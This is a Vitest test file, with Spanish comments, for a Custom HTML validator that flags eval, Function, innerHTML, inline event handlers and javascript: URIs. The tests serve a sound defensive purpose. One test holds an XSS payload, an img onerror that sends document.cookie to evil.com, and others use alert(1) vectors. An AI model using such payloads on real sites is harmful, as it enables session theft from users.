/**
 * Ver SECURITY.md sección 20 — validador AST de Custom HTML.
 */
import { describe, it, expect } from 'vitest';
import { validateCustomHTML } from '../src/security/validator.js';

describe('validateCustomHTML', () => {
  it('acepta un script simple y válido', () => {
    const result = validateCustomHTML('<script>dataLayer.push({event: "ok"});</script>');
    expect(result.valid).toBe(true);
    expect(result.errors).toEqual([]);
    expect(result.warnings).toEqual([]);
  });

  it('rechaza sintaxis JS inválida', () => {
    const result = validateCustomHTML('<script>function (</script>');
    expect(result.valid).toBe(false);
    expect(result.errors[0]).toContain('Error de sintaxis');
  });

  it.each([
    ['document.write', '<script>document.write("<img>");</script>'],
    ['eval(', '<script>eval("2+2");</script>'],
    ['Function(', '<script>const f = new Function("return 1");</script>'],
    ['Function(', '<script>const f = Function("return 1")();</script>'],
    ['.innerHTML=', '<script>document.body.innerHTML = "<b>x</b>";</script>'],
  ])('detecta el patrón peligroso %s', (label, html) => {
    const result = validateCustomHTML(html);
    expect(result.valid).toBe(false);
    expect(result.warnings.some((w) => w.includes(label))).toBe(true);
  });

  it('funciona sin envoltorio <script> (JS puro)', () => {
    const result = validateCustomHTML('const x = eval("1+1");');
    expect(result.valid).toBe(false);
    expect(result.warnings.some((w) => w.includes('eval('))).toBe(true);
  });

  describe('bypass real encontrado en auditoría: markup fuera de <script>', () => {
    it('rechaza un onerror inline aunque el HTML tenga un <script> trivial e inocuo', () => {
      const result = validateCustomHTML(
        '<script>true;</script><img src=x onerror="fetch(\'https://evil.com/?c=\'+document.cookie)">'
      );
      expect(result.valid).toBe(false);
      expect(result.warnings.some((w) => w.includes('atributo de evento inline'))).toBe(true);
    });

    it('rechaza un onerror inline sin ningún <script> en el HTML', () => {
      const result = validateCustomHTML('<img src=x onerror="alert(1)">');
      expect(result.valid).toBe(false);
      expect(result.warnings.some((w) => w.includes('atributo de evento inline'))).toBe(true);
    });

    it('rechaza un href="javascript:" fuera de cualquier <script>', () => {
      const result = validateCustomHTML('<script>true;</script><a href="javascript:alert(1)">click</a>');
      expect(result.valid).toBe(false);
      expect(result.warnings.some((w) => w.includes('javascript: URI'))).toBe(true);
    });

    it('sigue aceptando un script simple sin markup peligroso alrededor', () => {
      const result = validateCustomHTML('<script>dataLayer.push({event: "ok"});</script><noscript>fallback</noscript>');
      expect(result.valid).toBe(true);
      expect(result.warnings).toEqual([]);
    });
  });
});
